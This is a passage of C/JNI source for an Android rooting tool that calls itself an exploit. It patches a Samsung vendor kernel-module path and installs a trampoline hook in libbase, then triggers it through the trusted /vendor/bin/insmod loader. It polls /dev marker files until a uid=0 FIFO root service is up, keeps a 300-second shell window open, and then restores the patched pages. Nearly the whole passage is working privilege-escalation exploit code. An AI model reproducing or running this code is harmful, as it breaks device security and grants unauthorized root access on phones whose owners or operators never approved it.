    buf[n] = '\0';
    for (ssize_t i = 0; i < n; i++) {
        unsigned char c = (unsigned char)buf[i];
        if (c == '\n' || c == '\r' || c == '\t') continue;
        if (c < 0x20 || c > 0x7e) buf[i] = '?';
    }
    REPORTLN("vendor insmod stderr (first %d bytes): %s", (int)n, buf);
}

static int window_abort_requested(struct Reporter *reporter) {
    if (!g_window_close) return 0;
    REPORTLN("***ABORT***: foreground window closed; stopping before the next unsafe boundary");
    REPORTLN("@phase native_window_aborted");
    return 1;
}

/* Java closes the 300-second native window after the real uid=0 check. */
JNIEXPORT void JNICALL
Java_df_root_ExploitRunner_nativeCloseWindow(JNIEnv *env __attribute__((unused)), jclass clz __attribute__((unused))) {
    g_window_close = 1;
    __sync_synchronize();
}

/* Called only after the exec'd FIFO channel completes a fresh uid=0 check.
 * This releases restoration of the vacated stage; it never proves KernelSU
 * or the later df_self environment gates. */
JNIEXPORT void JNICALL
Java_df_root_ExploitRunner_nativeMarkRootServiceExternal(JNIEnv *env __attribute__((unused)), jclass clz __attribute__((unused))) {
    g_root_service_external = 1;
    __sync_synchronize();
}

JNIEXPORT jint JNICALL
Java_df_root_ExploitRunner_nativeRunAll(JNIEnv *env, jclass clz __attribute__((unused)),
                                               jobject reporter_obj,
                                               jstring koTargetPath,
                                               jint encapPort, jint spi,
                                               jbyteArray aesCbcKey,
                                               jbyteArray hmacKey, jint icvLen,
                                               jint senderPort,
                                               jboolean fastMode) {
    struct Reporter ro = {.env = env, .obj = reporter_obj}, *reporter = &ro;

    g_root_service_external = 0;
    g_round0_bad = 0;
    __sync_synchronize();
    g_encap_port  = (int)encapPort;
    g_sender_port = (int)senderPort;
    g_spi         = (uint32_t)spi;
    g_seq         = 1;
    g_icv_len     = (int)icvLen;

    jbyte *kb = (*env)->GetByteArrayElements(env, aesCbcKey, NULL);
    memcpy(g_aes_key, kb, 32);
    (*env)->ReleaseByteArrayElements(env, aesCbcKey, kb, JNI_ABORT);

    jbyte *hb = (*env)->GetByteArrayElements(env, hmacKey, NULL);
    memcpy(g_hmac_key, hb, 32);
    (*env)->ReleaseByteArrayElements(env, hmacKey, hb, JNI_ABORT);

    libbase_hzh4_ko_target = libbase_hzh4_data + libbase_hzh4_ko_target_off;
    const char *p = koTargetPath ? (*env)->GetStringUTFChars(env, koTargetPath, NULL) : NULL;
    int bad_target = !p || strcmp(p, kHzH4KoTarget) != 0 ||
                     strcmp(libbase_hzh4_ko_target, kHzH4KoTarget) != 0;
    if (p) (*env)->ReleaseStringUTFChars(env, koTargetPath, p);
    if (bad_target) {
        REPORTLN("unsupported HZH4 vendor target; the embedded 48-byte path is immutable");
        return 3;
    }
    g_fast_mode = fastMode ? 1 : 0;

    struct PatchRestore libbase_hzh4_r = {0};

    int rc = 3;
    int trigger_attempted = 0;
    time_t trigger_time = 0;
    if (window_abort_requested(reporter)) {
        rc = 4;
        goto done;
    }
    if (libbase_hzh4_len != 1168 ||
        (uint32_t)(libbase_hzh4_first_inst_copy - libbase_hzh4_data) != 1160) {
        REPORTLN("***ABORT***: HZH4 assembly layout is not 1160/1168 bytes");
        goto done;
    }
    if (native_hzh4_preflight(reporter)) goto done;
    if (preflight_hook_staging(reporter)) goto done;
    if (patch_ko(reporter)) goto done;
    if (window_abort_requested(reporter)) {
        rc = 4;
        goto done;
    }
    /* Keep the exact vendor path in the payload: the trusted Samsung
     * /vendor/bin/insmod loads the verified df_self image from this file. */
    REPORTLN("* trusted df_self loader: /vendor/bin/insmod -> vendor_modprobe");
    REPORTLN("@phase native_dfself_loader");
    REPORTLN("@phase native_patch_libbase_hzh4");
    if (prepare_hook(kHookLibrary, kHookSymbol,
                     libbase_hzh4_data, libbase_hzh4_len,
                     libbase_hzh4_start, libbase_hzh4_first_inst_copy,
                     reporter, &libbase_hzh4_r)) goto done;
    REPORTLN("@phase native_libbase_hzh4_prepared");

    REPORTLN("@phase native_stray_check");
    rc = 2;
    /* A retry proves only the final target bytes. It cannot prove where an
     * earlier write landed or that no collateral page was affected. Include
     * the vendor bridge in the same cumulative meter as crash_dump/libbase
     * and refuse to arm after ANY unresolved first-round divergence. */
    REPORTLN("stray meter: %d cumulative round-0 bad blocks (crash_dump + vendor + libbase)",
             g_round0_bad);
    if (g_round0_bad != 0) {
        REPORTLN("***ABORT***: unresolved first-round divergence; hook remains disarmed");
        rc = 3;
        goto done;
    }

    /* HZH4 0.3.5 proved that the old live-hook 500 ms settle can reboot
     * even with zero round-0 bad blocks and no observed early marker.
     * Keep the trampoline disarmed during this wait. Any marker here is
     * unexpected state, not permission to arm a second trigger. */
    REPORTLN("@phase native_settle_pages");
    usleep(500000);
    if (window_abort_requested(reporter)) {
        rc = 4;
        goto done;
    }
    int early_payload = has_marker("/dev/dfP0");
    int early_df = has_marker("/dev/df");
    int early_hook = has_marker("/dev/dfH");
    int early_clone_fail = has_marker("/dev/dfC1");
    int early_grandclone_fail = has_marker("/dev/dfC2");
    int early_grandchild = has_marker("/dev/dfG0");
    int early_exec = has_marker("/dev/dfX0");
    int early_exec_fail = has_marker("/dev/dfE1");
    int early_r0 = has_marker("/dev/dfr0");
    int early_r1 = has_marker("/dev/dfr1");
    int early_wb = has_marker("/dev/dfWB");
    int early_socket_fail = has_marker("/dev/dfSK");
    int early_bind_fail = has_marker("/dev/dfBT");
    int early_listen_fail = has_marker("/dev/dfLI");
    int early_external_exec = has_marker("/dev/dfEX");
    int early_daemon = has_marker("/dev/dfm0");
    int early_rooted = has_marker("/dev/dfROOTED");
    REPORTLN("pre-arm markers: p0=%d df=%d hook=%d c1=%d c2=%d g0=%d x0=%d e1=%d r0=%d r1=%d wb=%d sk=%d bt=%d li=%d ex=%d daemon=%d rooted=%d",
             early_payload, early_df, early_hook, early_clone_fail,
             early_grandclone_fail, early_grandchild, early_exec,
             early_exec_fail, early_r0, early_r1, early_wb,
             early_socket_fail, early_bind_fail, early_listen_fail,
             early_external_exec, early_daemon, early_rooted);
    if (early_payload || early_df || early_hook || early_clone_fail
            || early_grandclone_fail || early_grandchild || early_exec
            || early_exec_fail || early_r0 || early_r1 || early_wb
            || early_socket_fail || early_bind_fail || early_listen_fail
            || early_external_exec || early_daemon || early_rooted) {
        REPORTLN("***ABORT***: exploit markers appeared before hook arming");
        rc = 3;
        goto done;
    }

    /* Arm only after the page-cache wait. There is deliberately no sleep
     * between the armed checkpoint and the explicit trigger. */
    REPORTLN("@phase native_arm_hook");
    if (arm_hook(reporter, &libbase_hzh4_r)) {
        rc = 3;
        goto done;
    }
    REPORTLN("@phase native_hook_armed");
    if (window_abort_requested(reporter)) {
        rc = 4;
        goto done;
    }
    /* Log before the checkpoint: reporting that exact phase releases the
     * Java property traffic and may fire the armed hook immediately. */
    REPORTLN("* triggering trusted df_self + direct-exec FIFO root service...");
    REPORTLN("@phase native_dfself_broker_trigger");
    trigger_time = time(NULL);
    trigger_attempted = 1;
    if (createOrphanProcess(reporter) != 0) {
        rc = 3;
        goto done;
    }

    static const struct {
        const char *path;
        const char *msg;
        const char *phase;
        int         phase_rank;
    } markers[] = {
        /* Only markers emitted by the compact stage are polled. Later-stage
         * evidence comes first so a panic cannot regress the saved phase. */
        { "/dev/dfm0", "external FIFO root service ready; id still unproven", "native_daemon_ready", 3 },
        { "/dev/dfEX", "worker entered direct exec; external uid still unproven", "native_worker_exec", 2 },
        { "/dev/df", "libbase uid/tid gate passed; mutex acquired", "native_hook_mutex", 1 },
    };
    int seen[sizeof(markers)/sizeof(markers[0])] = {0};
    /* dfm0 opens only the Java verification window. The exact id -u output
     * and dfROOTED remain mandatory before any root declaration. */
    int saw_dfm0 = 0;
    int durable_rank = 0;

    for (int elapsed = 0; elapsed < 30000;) {
        /* Poll before the first sleep: a panic can arrive immediately after
         * the mutex or daemon marker is created. */
        for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++) {
            if (seen[j] || !has_marker(markers[j].path)) continue;
            seen[j] = 1;
            REPORTLN("%s", markers[j].msg);
            if (markers[j].phase_rank > durable_rank) {
                durable_rank = markers[j].phase_rank;
                REPORTLN("@phase %s", markers[j].phase);
            }
            if (!strcmp(markers[j].path, "/dev/dfm0")) saw_dfm0 = 1;
        }
        if (saw_dfm0) {
            rc = 0;
            REPORTLN("***EXTERNAL FIFO ROOT SERVICE*** (dfm0; exact id uid=0 still required)");
            if (!g_fast_mode) {
                int sec;
                for (sec = 0; sec < 300 && !g_window_close; sec++) {
                    if (sec % 150 == 0)
                        REPORTLN("=== SHELL %ds: shell window open%s ===",
                                 300 - sec,
                                 sec ? "" : "");
                    sleep(1);
                }
                if (sec < 300 || g_window_close)
                    REPORTLN("window closed early (load done, %ds)\n", sec);
            }
            goto done;
        }
        if (window_abort_requested(reporter)) {
            rc = 4;
            goto done;
        }
        int poll_ms = elapsed < 250 ? 1 : 10;
        usleep(poll_ms * 1000);
        elapsed += poll_ms;
    }
    REPORTLN("***FAILED***: check logs");
done:
    if (rc != 0 && trigger_attempted) report_insmod_error(reporter, trigger_time);
    REPORTLN("@phase native_cleanup");
    if (rc == 3) REPORTLN("***FAILED***: patch, trusted loader, or external FIFO service failed");
    REPORTLN("=== cleanup ===");
    int cleanup_rc = restore_hook(&libbase_hzh4_r, reporter);
    if (cleanup_rc == 0) {
        REPORTLN("@phase native_cache_drop");
        fadvise_drop(kCrashDump, reporter);
        REPORTLN("@phase native_cleanup_complete");
    } else {
        REPORTLN("native restoration was not confirmed; rc=0 cannot be returned");
        if (rc == 0) rc = 5;
    }
    free(libbase_hzh4_r.shell_orig);
    return rc;
}
